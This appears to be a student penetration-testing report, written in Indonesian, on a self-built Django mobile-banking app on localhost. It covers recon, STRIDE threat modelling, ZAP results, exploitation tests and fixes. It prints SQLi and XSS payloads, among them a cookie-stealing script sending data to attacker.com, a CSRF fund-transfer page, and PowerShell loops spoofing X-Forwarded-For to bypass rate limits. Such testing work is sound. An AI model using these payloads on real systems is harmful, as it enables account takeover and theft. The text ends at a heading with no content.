# Laporan Penetration Testing
## Mobile Banking Application — PKPL26/Kelompok 36 (LauSapePruy)

---

## 1. Pendahuluan

Laporan ini mendokumentasikan proses dan hasil penetration testing terhadap aplikasi **LauSape Bank**, sebuah Mobile Banking Application berbasis Django + SQLite yang telah dikembangkan pada Tugas 3. Pengujian dilakukan secara menyeluruh mengikuti lima tahapan standar pentesting:

1. Passive & Active Reconnaissance
2. Threat Modeling
3. Scanning & Enumeration
4. Exploitation & Testing
5. Reporting & Remediation

**Informasi Pengujian**

| Item | Keterangan |
|------|------------|
| Skenario | Mobile Banking Application |
| Framework | Django 5.x + SQLite |
| Target URL | http://127.0.0.1:8000 |
| Server | Django development server (WSGIServer/0.2 CPython/3.13.1) |
| OS Pengujian | Windows 11 |
| Browser | Google Chrome |
| Tools Utama | nmap, OWASP ZAP, Browser DevTools, PowerShell (Invoke-WebRequest) |
| Tanggal | 26 Mei 2026 |

---

## 2. Tahap 1 — Passive & Active Reconnaissance

### 2.1 Tujuan
Mengumpulkan informasi awal tentang target sebelum pengujian aktif: port terbuka, layanan yang berjalan, struktur endpoint, teknologi yang digunakan, dan informasi yang terekspos.

### 2.2 Passive Reconnaissance

Pengumpulan informasi tanpa berinteraksi langsung dengan target — dilakukan melalui inspeksi metadata publik aplikasi dan dokumentasi proyek.

| Informasi | Sumber | Hasil |
|-----------|--------|-------|
| Stack teknologi | `requirements.txt`, `manage.py` | Django 5.x, SQLite, Python 3.13.1 |
| Struktur endpoint | `mobile_banking/urls.py` + sub-app `urls.py` | Route accounts, transactions, admin-panel |
| Resource eksternal | Inspeksi template `base.html` | CDN Tailwind (`cdn.tailwindcss.com`), Google Fonts |
| Konfigurasi keamanan | `mobile_banking/settings.py`, `middleware.py` | `CsrfViewMiddleware`, `SecurityHeadersMiddleware`, `RateLimitMiddleware` aktif |

### 2.3 Active Reconnaissance — Port & Service Scanning (nmap)

Pemindaian port aktif dilakukan untuk memastikan layanan apa saja yang dapat dijangkau pada host target.

**Perintah:**
```bash
nmap -sV -p 1-10000 127.0.0.1
```

**Hasil:**
```
PORT     STATE SERVICE VERSION
8000/tcp open  http    WSGIServer/0.2 CPython/3.13.1
```

Hanya satu port aplikasi yang aktif (8000) selama sesi pengujian. Banner port mengungkap versi Python dan WSGI server yang dipakai.

### 2.4 Active Reconnaissance — Endpoint Discovery & Crawling (OWASP ZAP)

ZAP digunakan untuk melakukan **Spider** dan **AJAX Spider** sebagai crawler, mengumpulkan seluruh endpoint yang dapat diakses dari pintu masuk `http://127.0.0.1:8000/`.

**Konfigurasi sesi ZAP:**
- Mode: Standard
- Spider: Standard + AJAX Spider (Chrome headless)
- Context: `lausape-bank` dengan kredensial dummy nasabah untuk crawling authenticated area

**Endpoint yang teridentifikasi:**

| Path | Method | Akses |
|------|--------|-------|
| `/` | GET | Redirect ke `/accounts/login/` |
| `/accounts/login/` | GET, POST | Publik |
| `/accounts/register/` | GET, POST | Publik |
| `/accounts/logout/` | POST | Authenticated |
| `/accounts/profile/` | GET, POST | Authenticated |
| `/dashboard/` | GET | Nasabah |
| `/transfer/` | GET, POST | Nasabah |
| `/history/` | GET | Nasabah |
| `/history/<uuid>/` | GET | Nasabah |
| `/pay-bills/` | GET, POST | Nasabah |
| `/purchase/` | GET, POST | Nasabah |
| `/admin-panel/users/` | GET | Admin |
| `/admin-panel/users/<id>/unlock/` | POST | Admin |
| `/admin-panel/teller/customers/` | GET | Teller |
| `/admin-panel/teller/open-account/` | GET, POST | Teller |
| `/admin-panel/teller/deposit/` | GET, POST | Teller |
| `/static/*` | GET | Publik |

### 2.5 Informasi yang Terekspos

Beberapa informasi yang berpotensi dimanfaatkan attacker telah teridentifikasi:

- **Server banner**: `Server: WSGIServer/0.2 CPython/3.13.1` muncul di HTTP response header — memudahkan attacker memetakan kerentanan spesifik versi.
- **Pesan error login generik**: pesan "Username atau password salah." digunakan untuk semua kasus, sehingga *user enumeration* via pesan error tidak memungkinkan.
- **CDN pihak ketiga**: Tailwind dimuat dari `cdn.tailwindcss.com` tanpa atribut integrity (potensi supply chain).
- **Direktori `/static/`** terbuka untuk file CSS/JS tetapi tidak menjadi vektor karena tidak ada direktori listing.

---

## 3. Tahap 2 — Threat Modeling

### 3.1 Scope Aplikasi

Aplikasi yang diuji adalah **LauSape Bank** dengan tiga role utama: Nasabah, Teller, dan Supervisor (Admin). Berikut peta endpoint dan role yang diizinkan mengakses:

| Endpoint | Fitur | Role |
|----------|-------|------|
| `/accounts/login/` | Login | Semua role |
| `/accounts/register/` | Registrasi nasabah | Publik |
| `/dashboard/` | Ringkasan saldo & rekening | Nasabah |
| `/transfer/` | Transfer dana | Nasabah |
| `/history/` | Riwayat transaksi | Nasabah |
| `/pay-bills/` | Pembayaran tagihan | Nasabah |
| `/purchase/` | Pembelian/top-up produk digital | Nasabah |
| `/admin-panel/users/` | Manajemen pengguna | Admin/Supervisor |
| `/admin-panel/teller/customers/` | Data nasabah | Teller |
| `/admin-panel/teller/open-account/` | Buka rekening | Teller |
| `/admin-panel/teller/deposit/` | Setoran tunai | Teller |

### 3.2 Identifikasi Aset

| Aset | Lokasi | Sensitivitas |
|------|--------|--------------|
| Kredensial pengguna (password hash) | Tabel `accounts_user` | Kritis |
| Data saldo rekening | Tabel `transactions_account` | Kritis |
| Riwayat transaksi | Tabel `transactions_transaction` | Tinggi |
| Session ID pengguna | Cookie `sessionid` | Tinggi |
| CSRF Token | Cookie `csrftoken` | Sedang |
| Audit log aktivitas sistem | Tabel `accounts_auditlog` | Sedang |
| Informasi versi server | HTTP Response Header `Server` | Rendah |
| Resource eksternal (CDN) | Tailwind + Google Fonts | Sedang |

### 3.3 Identifikasi Threat Actor

| Threat Actor | Motivasi | Kapabilitas | Likelihood |
|--------------|----------|-------------|------------|
| Attacker Eksternal | Pencurian dana, credential theft | Teknis menengah, akses internet | Tinggi |
| Insider (Teller nakal) | Akses data nasabah tidak sah | Akses langsung ke sistem | Sedang |
| Script Kiddie | Iseng, eksploitasi celah umum | Tools otomatis (ZAP, SQLmap) | Tinggi |
| Competitor | Sabotase layanan | Teknis tinggi | Rendah |
| Pengguna tidak puas | Account takeover, DoS akun lain | Teknis rendah | Sedang |

### 3.4 STRIDE Analysis per Endpoint

**Endpoint `/accounts/login/`**

| Kategori | Ancaman | Likelihood | Impact | Risk |
|----------|---------|------------|--------|------|
| **S**poofing | Brute force password | Tinggi | Tinggi | **TINGGI** |
| **T**ampering | SQL Injection / XSS via field username | Sedang | Tinggi | **SEDANG** |
| **R**epudiation | Pengguna menyangkal aksi login | Rendah | Rendah | **RENDAH** |
| **I**nformation Disclosure | User enumeration via pesan error | Sedang | Sedang | **SEDANG** |
| **D**enial of Service | Account Lockout DoS terhadap nasabah lain | Tinggi | Tinggi | **TINGGI** |
| **E**levation of Privilege | Bypass autentikasi via SQLi | Rendah | Kritis | **SEDANG** |

**Endpoint `/transfer/` (POST)**

| Kategori | Ancaman | Likelihood | Impact | Risk |
|----------|---------|------------|--------|------|
| **S**poofing | CSRF: form eksternal melakukan transfer atas nama korban | Sedang | Kritis | **TINGGI** |
| **T**ampering | Manipulasi `amount` atau `destination_account` | Sedang | Kritis | **TINGGI** |
| **R**epudiation | Pengguna menyangkal transfer | Sedang | Tinggi | **SEDANG** |
| **I**nformation Disclosure | Bocornya data rekening tujuan | Rendah | Sedang | **RENDAH** |
| **D**enial of Service | Flooding endpoint transfer | Rendah | Sedang | **RENDAH** |
| **E**levation of Privilege | Akses endpoint tanpa login | Rendah | Kritis | **SEDANG** |

**Endpoint `/history/?q=` (GET)**

| Kategori | Ancaman | Likelihood | Impact | Risk |
|----------|---------|------------|--------|------|
| **T**ampering | SQL Injection via parameter `q` untuk akses data nasabah lain | Sedang | Tinggi | **SEDANG** |
| **I**nformation Disclosure | Melihat riwayat transaksi nasabah lain (IDOR) | Sedang | Tinggi | **SEDANG** |
| **D**enial of Service | Query mahal via search parameter | Rendah | Sedang | **RENDAH** |

**Endpoint `/admin-panel/` (Teller & Admin)**

| Kategori | Ancaman | Likelihood | Impact | Risk |
|----------|---------|------------|--------|------|
| **S**poofing | Akses admin tanpa autentikasi atau dengan role yang salah | Rendah | Kritis | **SEDANG** |
| **T**ampering | Modifikasi data nasabah oleh Teller yang tidak berwenang | Rendah | Tinggi | **SEDANG** |
| **E**levation of Privilege | Nasabah biasa mengakses halaman admin | Rendah | Kritis | **SEDANG** |

### 3.5 Risk Matrix Ringkas

```
              Impact: RENDAH   SEDANG          TINGGI
            ┌──────────────┬──────────────┬─────────────────┐
   Tinggi   │              │ SQL Injection│ Brute Force     │
            │              │ XSS Reflected│ CSRF            │
            │              │              │ Lockout DoS     │
            ├──────────────┼──────────────┼─────────────────┤
   Sedang   │ Server Leak  │ Session Hijck│ Rate Limit Byps │
            │              │              │                 │
            ├──────────────┼──────────────┼─────────────────┤
   Rendah   │ Repudiation  │ SRI Missing  │                 │
            │              │              │                 │
            └──────────────┴──────────────┴─────────────────┘
   Likelihood
```

### 3.6 Ancaman Prioritas

Berdasarkan analisis STRIDE, empat ancaman dengan prioritas mitigasi tertinggi yang akan diuji lebih lanjut pada tahap selanjutnya:

1. **Account Lockout DoS** — attacker dapat mengunci akun nasabah lain hanya dengan mengetahui username.
2. **Rate Limit Bypass via `X-Forwarded-For`** — header IP yang dapat dipalsukan membuka kembali celah brute force.
3. **CSP `unsafe-inline` & `unsafe-eval`** — memperluas dampak jika ada XSS di masa depan.
4. **Sub-Resource Integrity Missing** — CDN Tailwind dimuat tanpa verifikasi integritas.

---

## 4. Tahap 3 — Scanning & Enumeration

### 4.1 Tujuan
Mendeteksi kerentanan aplikasi baik secara otomatis (automated scan) maupun manual (manual review) yang mencakup minimal empat vektor: **SQL Injection**, **Code Injection (XSS/SSTI)**, **CSRF**, dan **Broken Authentication**.

### 4.2 Automated Scanning dengan OWASP ZAP

Pemindaian otomatis dilakukan menggunakan OWASP ZAP dengan konfigurasi berikut:

| Parameter | Nilai |
|-----------|-------|
| ZAP Version | 2.17.0 |
| Mode | Standard |
| Target | http://127.0.0.1:8000 |
| Scan Type | Spider + AJAX Spider + Active Scan + Passive Scan |
| Authentication | Form-based (context dengan kredensial nasabah dummy) |
| Policy | Default Policy (semua plugin aktif) |
| Tanggal Scan | 26 Mei 2026 — 20:28:11 |

**Laporan ZAP lengkap:** [https://drive.google.com/file/d/1zsfKhlFhjHW1jWdDTSzwTPTJwg2j30tB/view?usp=sharing](https://drive.google.com/file/d/1zsfKhlFhjHW1jWdDTSzwTPTJwg2j30tB/view?usp=sharing)

**Ringkasan Temuan ZAP**

| Risk Level | Jumlah Alert |
|------------|:------------:|
| High | 0 |
| Medium | 6 |
| Low | 7 |
| Informational | 5 |

**Detail Temuan Medium**

| Temuan | Instances | Endpoint Terdampak | Catatan |
|--------|-----------|--------------------|---------|
| Absence of Anti-CSRF Tokens | 1 | `POST /accounts/register/` (form di halaman Django debug error) | False positive — form `dpaste` muncul karena halaman debug Django ter-render saat POST register memicu HTTP 500. Bukan form aplikasi. |
| CSP: Failure to Define Directive with No Fallback | Systemic | Semua halaman | Direktif `frame-ancestors` dan `form-action` belum didefinisikan |
| CSP: `script-src` `unsafe-eval` | Systemic | Semua halaman | Diperlukan oleh runtime Tailwind CDN |
| CSP: `script-src` `unsafe-inline` | Systemic | Semua halaman | Tag `<script>` inline diperbolehkan |
| CSP: `style-src` `unsafe-inline` | Systemic | Semua halaman | Diperlukan untuk Tailwind utility injection |
| Sub Resource Integrity Attribute Missing | Systemic | `base.html` | `<script src="https://cdn.tailwindcss.com">` dan link Google Fonts tanpa `integrity` |

**Detail Temuan Low**

| Temuan | Instances | Endpoint Terdampak | Catatan |
|--------|-----------|--------------------|---------|
| Application Error Disclosure | 1 | `POST /accounts/register/` | HTTP 500 dengan halaman Django debug — `DEBUG=True` di lingkungan development |
| Cookie No HttpOnly Flag | Systemic | Cookie `csrftoken` | By design Django agar dapat dibaca form JS |
| Cross-Domain JavaScript Source File Inclusion | Systemic | `/`, `/accounts/login/`, `/accounts/register/`, `/purchase/`, `/transfer/` | Tailwind dimuat dari `cdn.tailwindcss.com` |
| Server Leaks Version Information via "Server" Header | Systemic | Semua response | Header `WSGIServer/0.2 CPython/3.13.1` |
| Strict-Transport-Security Header Not Set | 3 | `tracking-protection.cdn.mozilla.net` | Tidak berlaku untuk target aplikasi (artefak background sesi browser) |
| Timestamp Disclosure - Unix | 3 | `tracking-protection.cdn.mozilla.net` | Tidak berlaku untuk target aplikasi |
| X-Content-Type-Options Header Missing | 3 | `tracking-protection.cdn.mozilla.net` | Tidak berlaku untuk target aplikasi — header sudah aktif di aplikasi via `SECURE_CONTENT_TYPE_NOSNIFF=True` |

**Detail Temuan Informational**

| Temuan | Instances | Catatan |
|--------|-----------|---------|
| Authentication Request Identified | 1 | ZAP berhasil mengidentifikasi `POST /accounts/login/` sebagai endpoint autentikasi |
| Modern Web Application | 1 | Aplikasi terdeteksi memakai pattern web modern (link `onclick` tanpa `href`) |
| Retrieved from Cache | 3 | Hanya muncul pada response Mozilla CDN — bukan dari aplikasi |
| Session Management Response Identified | 13 | Token session `csrftoken` dan `sessionid` terdeteksi konsisten |
| User Controllable HTML Element Attribute (Potential XSS) | 5 | Heuristic pada `/accounts/login/` (username), `/pay-bills/` (biller_name, reference_number), `/transfer/` (description, destination_account) — terbukti tidak dapat dieksploitasi (lihat 5.5) |

> Catatan: Sesi pemindaian ZAP juga ter-crawl ke domain `https://tracking-protection.cdn.mozilla.net` sebagai background traffic dari browser. Temuan Low pada domain ini (HSTS, Timestamp, X-Content-Type) **tidak berlaku** untuk aplikasi LauSape Bank dan tercatat hanya untuk kelengkapan laporan ZAP.

### 4.3 Manual Enumeration

Selain ZAP, pengujian manual juga dilakukan terhadap empat vektor utama berikut:

#### 4.3.1 SQL Injection Enumeration

| Endpoint | Parameter | Probe | Indikator Kerentanan |
|----------|-----------|-------|----------------------|
| `/accounts/login/` | `username` | `' OR '1'='1`, `admin'--` | Response time, pesan error |
| `/history/` | `q` | `' UNION SELECT NULL--` | Error 500 / data tidak sesuai filter |
| `/admin-panel/teller/open-account/` | `username` | `admin'; DROP TABLE--` | Error 500 / form invalid |
| `/admin-panel/teller/deposit/` | `account_number` | `1111111111' OR '1'='1` | Error 500 / form invalid |

**Observasi:** Semua probe ditolak di level form (`ValidationError`) atau diperlakukan sebagai literal string oleh Django ORM. Tidak ada indikasi error SQL native yang terekspos.

#### 4.3.2 Code Injection / XSS Enumeration

| Endpoint | Parameter | Probe |
|----------|-----------|-------|
| `/accounts/login/` | `username` | `"><script>alert(1)</script>` |
| `/accounts/register/` | `first_name`, `last_name` | `<img src=x onerror=alert(1)>` |
| `/transfer/` | `description` | `{{7*7}}`, `{%import os%}` |
| `/pay-bills/` | `biller_name` | `<svg onload=alert(1)>` |

**Observasi:** Seluruh karakter berbahaya (`<`, `>`, `"`, `'`) di-encode menjadi HTML entities oleh Django auto-escape, dan field bebas teks memiliki allowlist regex yang menolak metakarakter.

#### 4.3.3 CSRF Enumeration

| Endpoint | Method | Probe |
|----------|--------|-------|
| `/transfer/` | POST | Submit tanpa header `X-CSRFToken` dan tanpa cookie `csrftoken` |
| `/pay-bills/` | POST | Submit dengan token kadaluarsa |
| `/purchase/` | POST | Submit dari origin berbeda (file HTML lokal) |
| `/admin-panel/teller/open-account/` | POST | Submit tanpa token |

**Observasi:** Semua request POST tanpa token valid menghasilkan HTTP `403 Forbidden` dengan halaman custom `csrf_failure.html`.

#### 4.3.4 Broken Authentication Enumeration

| Vektor | Probe |
|--------|-------|
| Akses tanpa autentikasi | Akses `/dashboard/`, `/transfer/`, `/history/`, `/admin-panel/*` dari sesi anonim |
| Brute force | 5 percobaan login berurutan dengan password salah |
| User enumeration | Submit username valid vs random untuk memeriksa perbedaan pesan |
| Account Lockout DoS | Coba kunci akun korban dengan 5x login gagal |
| Rate limit bypass | Variasi header `X-Forwarded-For` per request |
| Session fixation | Bandingkan session ID sebelum dan sesudah login |

**Observasi:** Empat dari enam vektor termitigasi. Dua kerentanan ditemukan dan ditindaklanjuti pada Tahap 4: **Account Lockout DoS** dan **Rate Limit Bypass via X-Forwarded-For**.

### 4.4 Ringkasan Tahap Scanning

| Kategori | Automated (ZAP) | Manual | Total Temuan |
|----------|:---------------:|:------:|:------------:|
| SQL Injection | 0 | 0 | 0 |
| Code Injection / XSS | 5 (Info — heuristic) | 0 | 5 |
| CSRF | 1 (false positive di debug page) | 0 | 1 |
| Broken Authentication | 0 | 2 | 2 |
| Security Misconfiguration (CSP, SRI, Server, Debug) | 11 | 0 | 11 |

---

## 5. Tahap 4 — Exploitation & Testing

### 5.1 Pendahuluan
Tahap ini melakukan percobaan eksploitasi terhadap kerentanan yang ditemukan pada Tahap 3 untuk memvalidasi tingkat keparahan riil. Setiap pengujian didokumentasikan dengan target, payload, langkah, dan hasil aktual.

### 5.2 EXP-01 — SQL Injection

**Target:** `/accounts/login/` (field `username`), `/history/?q=`

**Payload yang Diuji:**
```
' OR '1'='1
' OR '1'='1'--
' UNION SELECT username, password FROM accounts_user--
admin'--
```

**Langkah:**
1. Akses `/accounts/login/`, masukkan payload pada field username, password sembarang, klik **Masuk**.
2. Login sebagai nasabah, lalu akses `/history/?q=' OR '1'='1` dan amati apakah data nasabah lain terbocor.

**Hasil: MITIGATED**

Seluruh query menggunakan Django ORM dengan parameterized query. Payload diperlakukan sebagai literal string.

```python
# transactions/views.py
txn_list = txn_list.filter(description__icontains=q)
# ORM menghasilkan: WHERE description LIKE %q% (parameterized)
```
![result](image.png)
![no reaction from database](image-1.png)
Tidak ada raw SQL di seluruh codebase, sehingga risiko SQL Injection praktis nol.

### 5.3 EXP-02 — CSRF Attack

**Target:** `/transfer/` (POST), `/pay-bills/` (POST)

**File serangan (`csrf_attack.html`):**
```html
<html>
<body>
    <h1>Selamat! Anda memenangkan hadiah!</h1>
    <form id="csrf-form" method="POST"
          action="http://127.0.0.1:8000/transfer/">
        <input type="hidden" name="destination_account" value="9999999999">
        <input type="hidden" name="amount" value="1000000">
        <input type="hidden" name="description" value="hadiah">
    </form>
    <button onclick="document.getElementById('csrf-form').submit()">
        Klaim Hadiah
    </button>
</body>
</html>
```

**Langkah:**
1. Jalankan server (`python manage.py runserver`) dan login sebagai nasabah.
2. Catat saldo awal. Tanpa logout, buka file `csrf_attack.html` di tab baru.
3. Klik tombol **Klaim Hadiah**, lalu refresh dashboard banking.
4. Verifikasi via PowerShell:
   ```powershell
   curl -X POST http://127.0.0.1:8000/transfer/ `
       -H "Cookie: sessionid=YOUR_SESSION_ID" `
       -d "destination_account=9999999999&amount=100000&description=test"
   ```

**Hasil: MITIGATED**

Django `CsrfViewMiddleware` menolak semua request POST tanpa token valid dengan respons HTTP `403 Forbidden`. Saldo tidak berkurang.

```python
# mobile_banking/settings.py
'django.middleware.csrf.CsrfViewMiddleware',

# transfer.html
{% csrf_token %}

# mobile_banking/views.py
def csrf_failure(request, reason=''):
    return render(request, 'csrf_failure.html', status=403)
```
![result](image-2.png)

### 5.4 EXP-03 — Broken Authentication

#### 5.4.1 EXP-03a — Akses Tanpa Autentikasi

**Langkah:** Akses setiap endpoint sensitif dari browser incognito (tanpa sesi login).

| Endpoint | Ekspektasi | Hasil Aktual | Status |
|----------|------------|--------------|:------:|
| `/dashboard/` | Redirect ke login | Redirect `/accounts/login/?next=/dashboard/` | MITIGATED |
| `/transfer/` | Redirect ke login | Redirect `/accounts/login/?next=/transfer/` | MITIGATED |
| `/history/` | Redirect ke login | Redirect `/accounts/login/?next=/history/` | MITIGATED |
| `/pay-bills/` | Redirect ke login | Redirect `/accounts/login/?next=/pay-bills/` | MITIGATED |
| `/purchase/` | Redirect ke login | Redirect `/accounts/login/?next=/purchase/` | MITIGATED |
| `/admin-panel/users/` | 403 atau redirect | HTTP 403 Forbidden | MITIGATED |
| `/admin-panel/teller/customers/` | 403 atau redirect | HTTP 403 Forbidden | MITIGATED |

![result](image-3.png)

#### 5.4.2 EXP-03b — Brute Force & Account Lockout

**Langkah:**
1. Akses `/accounts/login/`.
2. Masukkan username valid (mis. `nasabah1`).
3. Coba 5 password salah berurutan: `password123`, `12345`, `nasabah1`, `qwerty`, `12345678`.
4. Amati pesan "Akun terkunci" pada percobaan ke-5.

**Hasil: MITIGATED** — Akun terkunci otomatis setelah 5 percobaan gagal berturut-turut.

![locked account](image-5.png)

#### 5.4.3 EXP-03c — Account Lockout DoS

**Deskripsi:** Mekanisme lockout disalahgunakan untuk mengunci akun nasabah yang sah; attacker hanya perlu mengetahui username target.

**Langkah:**
1. Buat dua akun: `nasabah_attacker` dan `nasabah_korban`.
2. Dari browser incognito, akses `/accounts/login/` dan masukkan username `nasabah_korban` dengan 5x password salah.
3. Coba login `nasabah_korban` menggunakan password yang **benar**.
4. Amati apakah muncul pesan "Akun terkunci".

**Hasil: RENTAN (Partial)**

Akun nasabah dapat dikunci oleh pihak lain. Tidak ada mekanisme anti-abuse (CAPTCHA atau auto-unlock berbasis waktu).

```python
# accounts/views.py — fragmen
user_obj.failed_login_count += 1
if user_obj.failed_login_count >= 5:
    user_obj.is_locked = True
# Tidak ada auto-unlock berbasis waktu
# Tidak ada CAPTCHA setelah n percobaan
```
![locked account](image-5.png)
#### 5.4.4 EXP-03d — Rate Limit Bypass via X-Forwarded-For

**Deskripsi:** `RateLimitMiddleware` memakai `X-Forwarded-For` untuk identifikasi IP. Header ini dapat dipalsukan klien.

**Lokasi kerentanan:**
```python
# mobile_banking/middleware.py
def _get_client_ip(request):
    x_forwarded_for = request.META.get('HTTP_X_FORWARDED_FOR')
    if x_forwarded_for:
        return x_forwarded_for.split(',')[0].strip()  # bisa dipalsukan
    return request.META.get('REMOTE_ADDR')
```

**Langkah verifikasi rate limit normal:**
```powershell
for ($i = 1; $i -le 11; $i++) {
    $response = Invoke-WebRequest "http://127.0.0.1:8000/accounts/login/" `
        -Method POST `
        -Body @{
            csrfmiddlewaretoken = "CSRF_TOKEN_DARI_HALAMAN"
            username = "testuser"
            password = "wrongpass$i"
        } -ErrorAction SilentlyContinue
    Write-Host "Request $i - Status: $($response.StatusCode)"
}
```

**Langkah bypass dengan X-Forwarded-For palsu:**
```powershell
for ($i = 1; $i -le 15; $i++) {
    $fakeIP = "10.0.0.$i"
    try {
        $response = Invoke-WebRequest `
            -Uri "http://127.0.0.1:8000/accounts/login/" `
            -Method POST `
            -Headers @{ "X-Forwarded-For" = $fakeIP } `
            -Body "username=testuser&password=wrongpass$i&csrfmiddlewaretoken=CSRF_TOKEN" `
            -ContentType "application/x-www-form-urlencoded" -ErrorAction Stop
        Write-Host "$fakeIP --> Status: $($response.StatusCode)"
    } catch {
        Write-Host "$fakeIP --> Error: $($_.Exception.Message)"
    }
}
```

**Hasil: RENTAN**

Header `X-Forwarded-For` tidak divalidasi terhadap daftar trusted proxy. Setiap request dengan IP palsu dianggap berasal dari host berbeda, sehingga akumulator rate limit tidak pernah terisi penuh dan brute force tetap memungkinkan.

![result](image-6.png)
![result](image-7.png)

### 5.5 EXP-04 — Code Injection / XSS

**Target:** `/accounts/login/` (field `username`)

**Payload:**
```
"><script>alert('XSS')</script>
"><img src=x onerror=alert(document.cookie)>
" onmouseover="alert('XSS')
"><script>document.location='http://attacker.com?c='+document.cookie</script>
```

**Langkah:**
1. Buka `/accounts/login/`, masukkan payload pada field username, password sembarang, klik **Masuk**.
2. Buka **View Page Source** (Ctrl+U) dan inspeksi atribut `value` pada input username via DevTools.

**Hasil: MITIGATED**

Django template engine melakukan HTML escaping otomatis. Payload dirender sebagai:
```html
value="&quot;&gt;&lt;script&gt;alert(&#x27;XSS&#x27;)&lt;/script&gt;"
```

Karakter `"`, `<`, `>`, `'` dikonversi menjadi HTML entities sehingga tidak dapat dieksekusi sebagai kode. Temuan ZAP "User Controllable HTML Element Attribute - Potential XSS" hanya bersifat heuristic dan tidak dapat dieksploitasi.

![result xss](image-8.png)

### 5.6 Ringkasan Eksploitasi

| Kode | Vektor | Status | Tingkat Risiko |
|------|--------|--------|----------------|
| EXP-01 | SQL Injection | MITIGATED | Rendah |
| EXP-02 | CSRF Attack | MITIGATED | Rendah |
| EXP-03a | Akses tanpa autentikasi | MITIGATED | Rendah |
| EXP-03b | Brute Force | MITIGATED | Rendah |
| EXP-03c | Account Lockout DoS | **RENTAN** | **Sedang** |
| EXP-03d | Rate Limit Bypass via XFF | **RENTAN** | **Sedang–Tinggi** |
| EXP-04 | XSS pada login form | MITIGATED | Rendah |

---

## 6. Tahap 5 — Reporting & Remediation

### 6.1 Ringkasan Akhir Temuan

| # | Temuan | Sumber | Risk | Status | Prioritas Perbaikan |
|:-:|--------|--------|------|--------|---------------------|
| 1 | Account Lockout DoS | Manual (EXP-03c) | Sedang | **RENTAN** | Tinggi |
| 2 | Rate Limit Bypass via X-Forwarded-For | Manual (EXP-03d) | Sedang–Tinggi | **RENTAN** | Tinggi |
| 3 | Application Error Disclosure (Django DEBUG page) | ZAP | Rendah–Sedang | TERKONFIRMASI | Tinggi (sebelum production) |
| 4 | CSP `frame-ancestors` & `form-action` missing | ZAP | Sedang | TERKONFIRMASI | Sedang |
| 5 | CSP allow `unsafe-eval` & `unsafe-inline` | ZAP | Sedang | TERKONFIRMASI | Sedang |
| 6 | SRI Missing pada Tailwind CDN & Google Fonts | ZAP | Sedang | TERKONFIRMASI | Sedang |
| 7 | Absence of Anti-CSRF Tokens (di Django debug page) | ZAP | Sedang | False Positive | — (hilang dengan `DEBUG=False`) |
| 8 | Server Version Disclosure | ZAP / Recon | Rendah | TERKONFIRMASI | Rendah |
| 9 | Cross-Domain JS Inclusion (Tailwind CDN) | ZAP | Rendah | TERKONFIRMASI | Rendah |
| 10 | Cookie `csrftoken` tanpa HttpOnly | ZAP | Rendah | By Design (Django) | Rendah |
| 11 | Potential XSS (User-controllable HTML attribute) | ZAP (Info) | Informational | TIDAK DAPAT DIEKSPLOITASI | — |

### 6.2 Saran Perbaikan

#### 6.2.1 Account Lockout DoS (Prioritas Tinggi)

Mekanisme lockout saat ini permanen dan dapat dipicu oleh pihak ketiga. Disarankan:

- Tambahkan **auto-unlock berbasis waktu** (misal 15–30 menit setelah lockout).
- Implementasikan **CAPTCHA** setelah 3 percobaan gagal untuk mempersulit otomasi.
- Gunakan **exponential backoff** sebagai gantinya, bukan lockout absolut.

```python
# Contoh rancangan auto-unlock
from datetime import timedelta
from django.utils import timezone

LOCKOUT_DURATION = timedelta(minutes=30)

if user_obj.is_locked:
    if user_obj.locked_at and timezone.now() - user_obj.locked_at > LOCKOUT_DURATION:
        user_obj.is_locked = False
        user_obj.failed_login_count = 0
        user_obj.save()
    else:
        messages.error(request, "Akun terkunci sementara. Coba lagi nanti.")
        return render(request, 'accounts/login.html', {'form': form})
```

#### 6.2.2 Rate Limit Bypass via X-Forwarded-For (Prioritas Tinggi)

Mempercayai header `X-Forwarded-For` tanpa validasi memungkinkan klien menyamarkan IP.

- Untuk environment development, gunakan **`REMOTE_ADDR`** sebagai sumber tunggal IP.
- Untuk production di belakang reverse proxy, gunakan library **`django-ipware`** dengan konfigurasi `TRUSTED_PROXIES` eksplisit.
- Pertimbangkan strategi rate limit berlapis: per IP + per username.

```python
# Versi aman: hanya pakai REMOTE_ADDR
def _get_client_ip(request):
    return request.META.get('REMOTE_ADDR')
```

#### 6.2.3 Application Error Disclosure / Django DEBUG Mode (Prioritas Tinggi sebelum production)

Selama scan ZAP, `POST /accounts/register/` memicu HTTP 500 dan Django menampilkan halaman debug penuh — lengkap dengan traceback, source code snippet, dan form "Switch to copy-and-paste view" yang mengirim data ke `dpaste.com`. Halaman debug inilah yang memunculkan false-positive ZAP **Absence of Anti-CSRF Tokens** (form `dpaste` tidak punya token CSRF).

- Pastikan `DEBUG=False` di environment production dan staging — hanya `True` di mesin developer.
- Tambahkan unit test untuk path gagal pada `register_view` agar tidak ada uncaught exception yang bocor.
- Konfigurasikan `ALLOWED_HOSTS` dan template error kustom (`templates/500.html`) sehingga response error tidak menampilkan traceback.

```python
# mobile_banking/settings.py — wajib untuk production
DEBUG = False
ALLOWED_HOSTS = ['lausape-bank.example.com']
```

#### 6.2.4 Content Security Policy (Prioritas Sedang)

CSP saat ini memperbolehkan `unsafe-inline` dan `unsafe-eval` karena kebutuhan runtime Tailwind CDN.

- Migrasi ke **Tailwind build statis** (Tailwind CLI / PostCSS) untuk menghilangkan kebutuhan `unsafe-eval`.
- Gunakan **nonce-based CSP** untuk script inline yang masih diperlukan.
- Tambahkan direktif `frame-ancestors 'none'` dan `form-action 'self'`.

```python
# Contoh perbaikan SecurityHeadersMiddleware
response['Content-Security-Policy'] = (
    "default-src 'self'; "
    "script-src 'self' 'nonce-{nonce}'; "
    "style-src 'self'; "
    "frame-ancestors 'none'; "
    "form-action 'self';"
)
```

#### 6.2.5 Sub-Resource Integrity (Prioritas Sedang)

Tag `<script>` Tailwind dimuat tanpa atribut `integrity`, sehingga modifikasi pada CDN dapat berdampak pada aplikasi.

```html
<!-- base.html — tambahkan integrity & crossorigin -->
<script src="https://cdn.tailwindcss.com"
        integrity="sha384-AbCdEf..."
        crossorigin="anonymous"></script>
```

Alternatif paling aman: host file Tailwind secara lokal di `static/`.

#### 6.2.6 Server Version Disclosure (Prioritas Rendah)

Header `Server: WSGIServer/0.2 CPython/3.13.1` membocorkan versi runtime. Di production:

- Gunakan WSGI server produksi (mis. Gunicorn) di belakang reverse proxy (Nginx) dengan `server_tokens off;`.
- Override header `Server` di middleware:
  ```python
  response['Server'] = 'LauSapeBank'
  ```

#### 6.2.7 Cookie csrftoken tanpa HttpOnly

